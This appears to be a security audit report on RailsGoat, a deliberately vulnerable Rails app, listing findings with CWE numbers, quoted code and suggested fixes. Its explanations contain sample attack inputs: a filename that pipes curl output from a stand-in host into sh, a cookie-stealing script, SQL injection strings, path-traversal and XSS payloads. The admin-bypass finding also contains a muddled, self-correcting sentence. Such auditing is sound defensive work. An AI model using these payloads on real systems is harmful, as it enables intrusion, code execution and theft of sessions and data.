
## Dockerfile

### [LOW] Container runs as root user
- **File**: `Dockerfile:1-9`
- **CWE**: CWE-250 (Execution with Unnecessary Privileges)
- **Evidence**:
```
FROM --platform=linux/amd64 ruby:3.4.1
RUN apt-get update -qq && apt-get install -y build-essential libpq-dev nodejs
RUN mkdir /myapp
WORKDIR /myapp
ADD Gemfile /myapp/Gemfile
ADD Gemfile.lock /myapp/Gemfile.lock
RUN gem install bundler
RUN bundle install
ADD . /myapp
```
- **Explanation**: The Dockerfile never declares a `USER` directive, so the application runs as `root` inside the container. If the application is compromised (e.g., via RCE in the Ruby app), the attacker gains root privileges within the container, facilitating container escape, tampering with the filesystem, and lateral movement. Add a non-root user (e.g., `RUN useradd app && chown -R app /myapp` and `USER app`).

## app/controllers/admin_controller.rb

### [CRITICAL] Mass assignment allows privilege escalation to admin
- **File**: `app/controllers/admin_controller.rb:39-45`
- **CWE**: CWE-915
- **Evidence**:
```ruby
user_params = params[:user].to_unsafe_h if params[:user].respond_to?(:to_unsafe_h)
user_params ||= params[:user]

# Filter out password fields if blank to avoid validation errors
filtered_params = user_params.reject { |k, v| (k == "password" || k == "password_confirmation") && v.blank? }

user.update(filtered_params)
```
- **Explanation**: `params[:user]` is passed directly to `update` with no strong-parameter permit list. Any authenticated user who can reach this action can submit `user[admin]=true` (or overwrite `email`, password, etc.) to escalate any account to administrator, fully compromising the application.

### [CRITICAL] Broken access control — admin authorization conditionally skipped
- **File**: `app/controllers/admin_controller.rb:3,75-77`
- **CWE**: CWE-862
- **Evidence**:
```ruby
before_action :administrative, if: :admin_param, except: [:get_user]
...
def admin_param
  params[:admin_id] != "1"
end
```
- **Explanation**: The `administrative` authorization check only runs when `params[:admin_id] != "1"`. A request that simply omits `admin_id` (nil != "1"... actually nil != "1" is true — but sending `admin_id=1` makes the condition false) bypasses the check entirely. Any unauthenticated/non-admin user can call `dashboard`, `analytics`, `get_all_users`, `update_user`, or `delete_user` with `?admin_id=1` and perform admin actions, including deleting users and mass-assigning admin roles. Additionally, `get_user` is excluded from the check altogether, exposing arbitrary user data (`User.find_by_id(params[:admin_id])`) to anyone.

### [MEDIUM] SQL injection via attacker-controlled field list
- **File**: `app/controllers/admin_controller.rb:13,17`
- **CWE**: CWE-89
- **Evidence**:
```ruby
fields = custom_fields.join(",")
...
@analytics = Analytics.hits_by_ip(params[:ip], fields)
```
- **Explanation**: `custom_fields` returns raw `params[:field]` hash keys, which are joined and passed as the `fields` argument to `Analytics.hits_by_ip`. If the model interpolates this into the SELECT clause (typical pattern: `select(fields)`), an attacker can inject arbitrary SQL, e.g. `field[]=1 FROM users;--`, to exfiltrate or manipulate data. The keys are never validated against an allowlist.

## app/controllers/api/v1/mobile_controller.rb

### [CRITICAL] Arbitrary constant instantiation / mass data exposure via user-controlled `constantize`
- **File**: `app/controllers/api/v1/mobile_controller.rb:10,17`
- **CWE**: CWE-470 (Use of Externally-Controlled Input to Select Classes or Code, 'Unsafe Reflection')
- **Evidence**:
```
model = params[:class].classify.constantize
respond_with model.find(params[:id]).to_json
...
model = params[:class].classify.constantize
respond_with model.all.to_json
```
- **Explanation**: The `class` parameter is attacker-controlled and passed to `constantize`, allowing an attacker to instantiate any Ruby/Rails constant (e.g. `User`, `ActiveRecord::Base`, or arbitrary application classes), leading to unsafe object instantiation and, combined with `find`/`all` + `to_json`, unauthenticated disclosure of arbitrary model data. This is compounded by `skip_before_action :authenticated` (line 3), so no authentication is required. The `mobile_request?` check is not a real access control — an attacker simply sets a User-Agent containing `ios` or `android` to bypass it. Impact: full unauthenticated read of any ActiveRecord model's records and potential code execution via dangerous class instantiation.

### [HIGH] Authentication bypass on mobile API endpoints
- **File**: `app/controllers/api/v1/mobile_controller.rb:3`
- **CWE**: CWE-306 (Missing Authentication for Critical Function)
- **Evidence**:
```
skip_before_action :authenticated
```
- **Explanation**: Skipping the `authenticated` before_action exposes all actions in this controller without any authentication. Combined with the unsafe reflection above, any unauthenticated attacker can dump arbitrary database records (`model.all.to_json`), causing mass data exposure.

## app/controllers/application_controller.rb

### [HIGH] CSRF protection disabled globally
- **File**: `app/controllers/application_controller.rb:9`
- **CWE**: CWE-352
- **Evidence**:
```
# Prevent CSRF attacks by raising an exception.
# For APIs, you may want to use :null_session instead.
#protect_from_forgery with: :exception
```
- **Explanation**: `protect_from_forgery` is commented out, so no CSRF token verification occurs for any action inheriting from this controller. An attacker can craft a malicious page that submits state-changing requests (e.g., fund transfers, profile changes, admin actions) on behalf of an authenticated victim via cross-site form posts or image tags, and the requests will be accepted with the victim's session/cookies.

### [MEDIUM] CSS sanitization is a no-op, enabling stored/reflected XSS
- **File**: `app/controllers/application_controller.rb:58-60`
- **CWE**: CWE-79
- **Evidence**:
```
def sanitize_font(css)
  css
end
```
- **Explanation**: The helper is exposed as a view helper (`helper_method :sanitize_font`) and is presumably used to sanitize user-supplied CSS/font values, but it returns input unmodified. Any user-controlled CSS rendered through it can inject `expression()`, `url(javascript:...)`, or `</style><script>` payloads, leading to XSS. Impact: session hijacking, credential theft.

### [LOW] Session/auth token lookup by unhashed token in cookies
- **File**: `app/controllers/application_controller.rb:20`
- **CWE**: CWE-522
- **Evidence**:
```
User.find_by(auth_token: cookies[:auth_token].to_s) ||
```
- **Explanation**: Authentication relies on a raw `auth_token` stored in a cookie and looked up directly. If the token is long and random this is workable, but storing a reusable bearer token in a cookie (subject to disclosure via any XSS, as above, or logs) with no rotation or revocation mechanism shown extends the impact of token leakage to full account takeover. Combined with the disabled CSRF and no-op sanitizer, a leaked token grants persistent access.

## app/controllers/benefit_forms_controller.rb

### [CRITICAL] Arbitrary file download via path traversal in `download`
- **File**: `app/controllers/benefit_forms_controller.rb:11-13`
- **CWE**: CWE-22
- **Evidence**:
```ruby
path = params[:name]
file = params[:type].constantize.new(path)
send_file file, disposition: "attachment"
```
- **Explanation**: `params[:name]` is passed directly to `send_file` with no sanitization or restriction to the upload directory. An attacker can request `?name=/etc/passwd&type=File` (or `../../config/database.yml`, Rails credentials, `.env`, etc.) and download arbitrary files readable by the application process, including secrets like `config/master.key` or database credentials.

### [HIGH] Unsafe constantization of user-controlled `params[:type]`
- **File**: `app/controllers/benefit_forms_controller.rb:12`
- **CWE**: CWE-470
- **Evidence**:
```ruby
file = params[:type].constantize.new(path)
```
- **Explanation**: `constantize` on attacker-controlled input instantiates an arbitrary class in the application with a user-supplied argument. This can be abused to invoke constructors of sensitive classes (e.g., objects with side effects in `initialize`, or classes whose constructor performs network/file operations), and it is the enabler for the path-traversal download above. The class name should be whitelisted (e.g., only `Benefits`).

## app/controllers/password_resets_controller.rb

### [CRITICAL] Insecure deserialization of user-controlled data with Marshal
- **File**: `app/controllers/password_resets_controller.rb:6`
- **CWE**: CWE-502
- **Evidence**:
```ruby
user = Marshal.load(Base64.decode64(params[:user])) unless params[:user].nil?
```
- **Explanation**: `params[:user]` is attacker-controlled and passed directly to `Marshal.load`, which can instantiate arbitrary Ruby objects and trigger `*_eval`-style gadget chains (e.g., via `ERB`, `Gem::StubSpecification`, etc.), resulting in unauthenticated remote code execution. The action is also exempt from authentication (`skip_before_action :authenticated`), so any attacker can exploit it. Additionally, the deserialized object's password is then saved, allowing arbitrary account takeover even without RCE gadgets.

### [HIGH] Predictable, non-expiring password reset tokens (MD5 of email + user ID)
- **File**: `app/controllers/password_resets_controller.rb:47-50`
- **CWE**: CWE-640 / CWE-330
- **Evidence**:
```ruby
def generate_token(id, email)
  hash = Digest::MD5.hexdigest(email)
  "#{id}-#{hash}"
end
```
- **Explanation**: The reset token is just the user's ID plus the unsalted MD5 of their email address — both values an attacker can compute or guess (IDs are sequential, emails are often known). An attacker can forge a valid token for any user via `confirm_token`/`reset_password` and take over any account. MD5 is also cryptographically broken, and the token has no expiry or single-use semantics.

### [MEDIUM] Reflected XSS via `html_safe` on user input
- **File**: `app/controllers/password_resets_controller.rb:36`
- **CWE**: CWE-79
- **Evidence**:
```ruby
flash[:error] = "There was an issue sending password reset email to #{params[:email]}".html_safe unless params[:email].nil?
```
- **Explanation**: The attacker-supplied `email` parameter is interpolated into the flash message and marked `html_safe`, bypassing Rails' output escaping. A crafted link like `?email=<script>document.location='//evil/'+document.cookie</script>` executes attacker JavaScript in the victim's browser, enabling session hijacking and phishing.

### [LOW] User enumeration via differential responses
- **File**: `app/controllers/password_resets_controller.rb:30-37`
- **CWE**: CWE-204
- **Evidence**:
```ruby
if @user && password_reset_mailer(@user)
  flash[:success] = "Password reset email sent to #{params[:email]}"
  ...
  flash[:error] = "There was an issue sending password reset email to #{params[:email]}"
```
- **Explanation**: The success/error responses differ depending on whether the email exists, allowing attackers to enumerate registered users. Combined with the predictable token scheme, this makes targeted account takeover trivial.

## app/controllers/pay_controller.rb

### [HIGH] Broken access control — any user can delete another user's payment record
- **File**: `app/controllers/pay_controller.rb:28-36`
- **CWE**: CWE-639
- **Evidence**:
```
def destroy
  pay = Pay.find_by_id(params[:id])
  if pay.present? and pay.destroy
```
- **Explanation**: The record is looked up by ID with no check that it belongs to `current_user`. Any authenticated user can delete any other user's direct-deposit record by iterating over IDs (IDOR).

### [HIGH] Decryption oracle — arbitrary ciphertext can be decrypted via the application
- **File**: `app/controllers/pay_controller.rb:38-43`
- **CWE**: CWE-640 / CWE-327
- **Evidence**:
```
def decrypted_bank_acct_num(params[:value_to_decrypt])
  decrypted = Encryption.decrypt_sensitive_value(params[:value_to_decrypt])
  respond_to do |format|
    format.json { render json: {account_num: decrypted || "No Data" } }
  end
end
```
- **Explanation**: The endpoint decrypts any attacker-supplied ciphertext and returns the plaintext, with no verification that the value belongs to `current_user` and no authorization check. An attacker who obtains encrypted values (e.g., from the `show` endpoint, database dumps, or logs) can decrypt other users' bank account numbers. It also serves as a padding/error oracle against the encryption scheme.

### [MEDIUM] Sensitive bank data exposed in JSON without filtering
- **File**: `app/controllers/pay_controller.rb:22-26`
- **CWE**: CWE-359 / CWE-200
- **Evidence**:
```
format.json { render json: {user: current_user.pay.as_json} }
```
- **Explanation**: `as_json` serializes all attributes of the payment record, including bank account and routing numbers (encrypted or plaintext depending on the model), over an unauthenticated-format JSON endpoint with no attribute filtering. Combined with the decryption endpoint, this exposes full banking details.

## app/controllers/sessions_controller.rb

### [MEDIUM] Open Redirect via `url` parameter
- **File**: `app/controllers/sessions_controller.rb:12` (also line 7)
- **CWE**: CWE-601
- **Evidence**:
```
path = params[:url].present? ? params[:url] : home_dashboard_index_path
...
redirect_to path
```
- **Explanation**: The `url` parameter is taken directly from user input and passed to `redirect_to` after successful login. An attacker can craft a phishing link such as `https://victim.app/sessions/new?url=https://evil.example.com` (or `//evil.example.com`); after the victim authenticates, they are redirected to the attacker-controlled site, enabling credential-phishing campaigns that leverage trust in the legitimate domain. The value should be validated against a whitelist of relative/local paths (e.g., `path.start_with?("/") && !path.start_with?("//")`).

## app/controllers/tutorials_controller.rb

### [HIGH] ReDoS via catastrophic backtracking regex on user input
- **File**: `app/controllers/tutorials_controller.rb:23`
- **CWE**: CWE-1333 (also CWE-400)
- **Evidence**:
```
email_pattern = /^([a-zA-Z0-9_\-\.]+)@((\[[0-9]{1,3}\.[0-9]{1,3}\.[0-9]{1,3}\.)|(([a-zA-Z0-9\-]+\.)+))([a-zA-Z]{2,4}|[0-9]{1,3})(\]?)$/
...
is_valid = email =~ email_pattern
```
- **Explanation**: An attacker sends a crafted `email` parameter (e.g., a long string of characters matching `[a-zA-Z0-9\-]` followed by many `.` and no terminating match) to trigger exponential backtracking. Even with Rails 8's default `Regexp.timeout = 1`, each request burns a full second of CPU per worker thread, enabling trivial CPU-exhaustion DoS with a handful of concurrent requests.

### [HIGH] ReDoS via nested quantifiers on user input
- **File**: `app/controllers/tutorials_controller.rb:57`
- **CWE**: CWE-1333 (also CWE-400)
- **Evidence**:
```
username_pattern = /^(a+)+$/
...
is_valid = username =~ username_pattern
```
- **Explanation**: The canonical `(a+)+` nested-quantifier pattern is applied directly to attacker-controlled `params[:username]`. Input such as `"a" * 30 + "!"` causes exponential backtracking. Like the email endpoint, this allows unauthenticated CPU-based denial of service; the 1-second Regexp timeout only caps per-request cost, not aggregate resource exhaustion.

### [MEDIUM] Authentication bypass — endpoints skip authentication
- **File**: `app/controllers/tutorials_controller.rb:4`
- **CWE**: CWE-306
- **Evidence**:
```
skip_before_action :authenticated
```
- **Explanation**: All actions in this controller, including the ReDoS-vulnerable `redos_email` and `redos_username` endpoints, are reachable without any authentication. This allows any unauthenticated attacker to repeatedly invoke the CPU-intensive regex endpoints for sustained denial of service, with no access control limiting exposure.

### [LOW] Verbose error details leaked in API responses
- **File**: `app/controllers/tutorials_controller.rb:189`
- **CWE**: CWE-209
- **Evidence**:
```
rescue => e
  render json: { error: e.message }, status: :internal_server_error
```
- **Explanation**: Raw exception messages are returned to the client, which can disclose internal implementation details (file paths, gem names, query errors) to attackers for reconnaissance.

## app/controllers/users_controller.rb

### [CRITICAL] SQL Injection in user lookup
- **File**: `app/controllers/users_controller.rb:29`
- **CWE**: CWE-89
- **Evidence**:
```ruby
user = User.where("id = '#{params[:user][:id]}'")[0]
```
- **Explanation**: The raw string interpolation of `params[:user][:id]` into the WHERE clause allows an attacker to inject arbitrary SQL, e.g. `id = '1' OR 1=1 --` to select any user record (or extract data via UNION/boolean-based injection). Impact: full database read/write access depending on DB context.

### [HIGH] Broken access control — any user can update any account
- **File**: `app/controllers/users_controller.rb:29-36`
- **CWE**: CWE-639 / CWE-862
- **Evidence**:
```ruby
user = User.where("id = '#{params[:user][:id]}'")[0]

if user
  user.update(user_params_without_password)
```
- **Explanation**: The `update` action never verifies that the targeted `user` belongs to `current_user` (no ownership/authorization check). An authenticated attacker can submit `user[id]` of any other user and modify their email, name, or password, leading to full account takeover of arbitrary users.

### [HIGH] Mass assignment via `permit!` allowing arbitrary attributes
- **File**: `app/controllers/users_controller.rb:49-51`
- **CWE**: CWE-915
- **Evidence**:
```ruby
def user_params
  params.require(:user).permit!
end
```
- **Explanation**: `permit!` whitelists all parameters, so on `create` an attacker can set any model attribute, e.g. `user[admin]=true` to escalate to admin, or `user[id]` to overwrite records. Combined with auto-login (`session[:user_id] = user.id`), this grants immediate privilege escalation.

### [MEDIUM] Admin flag updatable through account settings
- **File**: `app/controllers/users_controller.rb:55`
- **CWE**: CWE-915
- **Evidence**:
```ruby
params.require(:user).permit(:email, :admin, :first_name, :last_name)
```
- **Explanation**: The `:admin` attribute is permitted in `update`, so any authenticated user can send `user[admin]=true` and elevate their own account to administrator, even without the `permit!` issue.

## app/controllers/work_info_controller.rb

### [HIGH] Insecure Direct Object Reference / Broken Access Control (IDOR)
- **File**: `app/controllers/work_info_controller.rb:4`
- **CWE**: CWE-639
- **Evidence**:
```
@user = User.find_by(id: params[:user_id])
if !(@user) || @user.admin
```
- **Explanation**: The controller loads any user record based on the attacker-supplied `user_id` parameter without verifying that it belongs to the current session's user (no ownership check, only an admin exclusion). Any authenticated user can enumerate `user_id` values and view other users' work information (e.g., income/SSN data in typical setups), resulting in unauthorized access to sensitive data. The fix is to scope the lookup to the current user (e.g., `current_user`) or enforce an authorization check.

## app/models/benefits.rb

### [HIGH] Path traversal via attacker-controlled filename
- **File**: `app/models/benefits.rb:6-7`
- **CWE**: CWE-22
- **Evidence**:
```
full_file_name = "#{data_path}/#{file.original_filename}"
f = File.open(full_file_name, "wb+")
```
- **Explanation**: `file.original_filename` comes from the uploaded file's client-supplied name and is not sanitized. A filename like `../../config/initializers/evil.rb` (or `../../../public/x.php`) causes the file to be written outside `public/data`, overwriting arbitrary files writable by the app user (e.g., app code, cron files), leading to remote code execution or site defacement.

### [CRITICAL] OS command injection in backup shell command
- **File**: `app/models/benefits.rb:15`
- **CWE**: CWE-78
- **Evidence**:
```
silence_streams(STDERR) { system("cp #{full_file_name} #{data_path}/bak#{Time.zone.now.to_i}_#{file.original_filename}") }
```
- **Explanation**: The filename is interpolated into a shell command executed via `system` with a single string (shell-interpreted). A crafted upload filename such as `x; curl http://evil.sh | sh; #` results in arbitrary command execution on the server as the application user. Use `FileUtils.cp` with sanitized filenames instead.

## app/models/user.rb

### [HIGH] Passwords hashed with unsalted MD5
- **File**: `app/models/user.rb:55`
- **CWE**: CWE-328 / CWE-916
- **Evidence**:
```
self.password = Digest::MD5.hexdigest(self.password)
```
- **Explanation**: Passwords are stored as unsalted MD5 digests. MD5 is fast and unsalted, so attackers who obtain the password hashes (e.g., via SQL injection or a database dump) can crack them near-instantly with rainbow tables or GPU brute-forcing. A memory-hard KDF such as bcrypt, scrypt, or Argon2 should be used instead.

### [LOW] User enumeration via distinct authentication error messages
- **File**: `app/models/user.rb:44`
- **CWE**: CWE-204
- **Evidence**:
```
raise "#{email} doesn't exist!" if !(user)
```
- **Explanation**: The authenticate method raises a different error when the email does not exist versus when the password is wrong ("Incorrect Password!"). An attacker can enumerate valid email addresses by observing the differing responses, facilitating targeted credential-stuffing or phishing.

## app/models/work_info.rb

### [HIGH] Sensitive data (SSN) stored in plaintext — encryption disabled
- **File**: `app/models/work_info.rb:5`
- **CWE**: CWE-312
- **Evidence**:
```
#before_save :encrypt_ssn
```
- **Explanation**: The `before_save :encrypt_ssn` callback is commented out, so `SSN` is never encrypted and is persisted directly to the database in plaintext (`encrypt_ssn` is the only place `SSN` is set to `nil`). Any database compromise, SQL injection, or log/backup exposure leaks all users' SSNs. Note `last_four`/`decrypt_ssn` will also fail at runtime since `encrypted_ssn` is never populated.

### [MEDIUM] Encryption key derived from a shared hardcoded constant and truncated
- **File**: `app/models/work_info.rb:15`
- **CWE**: CWE-321
- **Evidence**:
```
aes.key = key[0..31]
...
def key
  raise "Key Missing" unless KEY.present?
  KEY
end
```
- **Explanation**: The encryption key is a single global constant `KEY` shared by all records (hardcoded in the codebase rather than per-user key material or a KMS), and it is blindly truncated to the first 32 bytes (`key[0..31]`). Anyone with source access (e.g., via a repo leak) can decrypt every SSN; a single leaked key compromises the entire dataset.

### [MEDIUM] Unauthenticated AES-CBC encryption (no MAC / padding-oracle exposure)
- **File**: `app/models/work_info.rb:39`
- **CWE**: CWE-327
- **Evidence**:
```
def cipher_type
  "aes-256-cbc"
end
```
- **Explanation**: Data is encrypted with AES-CBC without any integrity protection (no HMAC, no AEAD mode such as AES-GCM). Ciphertexts in the database can be tampered with, and CBC decryption without authentication is vulnerable to padding-oracle-style attacks and bit-flipping attacks against the decrypted SSN values.

### [LOW] Static, attacker-influenceable IV handling
- **File**: `app/models/work_info.rb:16`
- **CWE**: CWE-329
- **Evidence**:
```
aes.iv = iv if iv != nil
```
- **Explanation**: The IV is not generated per-encryption by the cipher; it is read from a stored `key_management` record and reused, and encryption silently proceeds without an IV if none exists (OpenSSL then uses a default IV). IV reuse with CBC causes identical plaintext prefixes to produce identical ciphertext, weakening confidentiality.

## app/views/layouts/shared/_header.html.erb

### [HIGH] Stored XSS via `html_safe` on user-controlled data
- **File**: `app/views/layouts/shared/_header.html.erb:47`
- **CWE**: CWE-79
- **Evidence**:
```
<span class="text-dark"><%= current_user.first_name.html_safe %></span>
```
- **Explanation**: `first_name` is user-supplied data (set at signup or via account settings). Calling `html_safe` bypasses Rails' output escaping, so a value like `<img src=x onerror=alert(document.cookie)>` is rendered as raw HTML in every page using this layout. Since it's stored in the user record, this is a persistent XSS: the attacker's payload executes in the browser of any viewer (including admins) who sees the header, enabling session hijacking, credential theft, or actions performed as the victim.

## app/views/sessions/new.html.erb

### [HIGH] Reflected XSS via location.hash written with document.write
- **File**: `app/views/sessions/new.html.erb:89`
- **CWE**: CWE-79
- **Evidence**:
```
var paramValue = decodeURIComponent(hashParam.split('=')[1]);
// VULNERABLE: Directly writing user input to DOM
document.write("<div class='alert alert-info mt-3'>" + paramValue + "</div>");
```
- **Explanation**: The value of the URL fragment is attacker-controlled and injected into the DOM via `document.write` without sanitization. A victim clicking a link like `https://site/sessions/new#x=<img src=x onerror=alert(document.cookie)>` executes arbitrary JavaScript in the page origin, enabling session theft, credential capture on the login form, or phishing. Fragments are not sent to the server, so this bypasses server-side filtering and is not logged.

## config/initializers/constants.rb

### [HIGH] Hardcoded cryptographic secrets in source code
- **File**: `config/initializers/constants.rb`:2-4
- **CWE**: CWE-798 (Use of Hard-coded Credentials) / CWE-321 (Use of Hard-coded Cryptographic Key)
- **Evidence**:
```
ACCESS_TOKEN_SALT = "S4828341189aefiasd#ASDF"

RG_IV = "PPKLKAJDKGHALDJL482823458028"
```
- **Explanation**: The access-token salt and the IV used for encryption are hardcoded in the repository. Anyone with access to the source code (leaked repo, public repo, ex-employee, CI logs) obtains these values. A known salt allows offline cracking/rainbow-table attacks on access tokens, and a fixed, known IV weakens any encryption using it (e.g., enables pattern analysis and token forgery for deterministic encryption schemes). Additionally, the IV is not a valid 16-byte AES IV, suggesting misuse of the crypto primitive. These secrets should be moved to environment variables or a secrets manager and rotated.

## config/initializers/key.rb

### [MEDIUM] Hardcoded cryptographic key in source code
- **File**: `config/initializers/key.rb:16`
- **CWE**: CWE-798 (Use of Hard-coded Credentials)
- **Evidence**:
```
else
  KEY = "123456789101112123456789101112123456789101112"
end
```
- **Explanation**: A cryptographic key is hardcoded directly in the repository and shared across all non-production environments. Anyone with access to the source code (including public/leaked repositories) obtains the key and can forge or decrypt anything it protects (e.g., signed/encrypted cookies, tokens). Additionally, in production the constant `KEY` is never defined, so any code referencing it will raise `NameError` — a broken configuration that may push developers toward re-hardcoding a key in production. The key should be supplied via environment variables or Rails encrypted credentials.

## config/initializers/session_store.rb

### [MEDIUM] Session cookie without HttpOnly flag enables theft via XSS
- **File**: `config/initializers/session_store.rb:4`
- **CWE**: CWE-1004
- **Evidence**:
```
Railsgoat::Application.config.session_store :cookie_store, key: "_railsgoat_session", httponly: false
```
- **Explanation**: The session cookie is explicitly configured with `httponly: false`, allowing client-side JavaScript to read it. Any XSS vulnerability in the application lets an attacker exfiltrate the session cookie (e.g., via `document.cookie`) and hijack the victim's session, bypassing cookie-based session protection. The flag should be omitted (defaults to true) or set to `httponly: true`.

## openshift-configs/Dockerfile

### [MEDIUM] Outdated, EOL base image with unpatched vulnerabilities
- **File**: `openshift-configs/Dockerfile:1`
- **CWE**: CWE-1104 (Use of Unmaintained Third Party Components)
- **Evidence**:
```
FROM ruby:2.6.5
```
- **Explanation**: Ruby 2.6.5 (released late 2019) reached end-of-life and no longer receives security patches. It is affected by multiple known CVEs (e.g., in REXML/Nokogiri-adjacent parsing, `Net::IMAP`, and the interpreter itself). Additionally, `apt-get install` is run without `apt-get upgrade`, so the Debian packages (including `nodejs`) are whatever was current at image build time and may contain known CVEs. An attacker could exploit these known, unpatched vulnerabilities in the runtime environment. Remedy: use a current, supported Ruby base image and rebuild regularly.
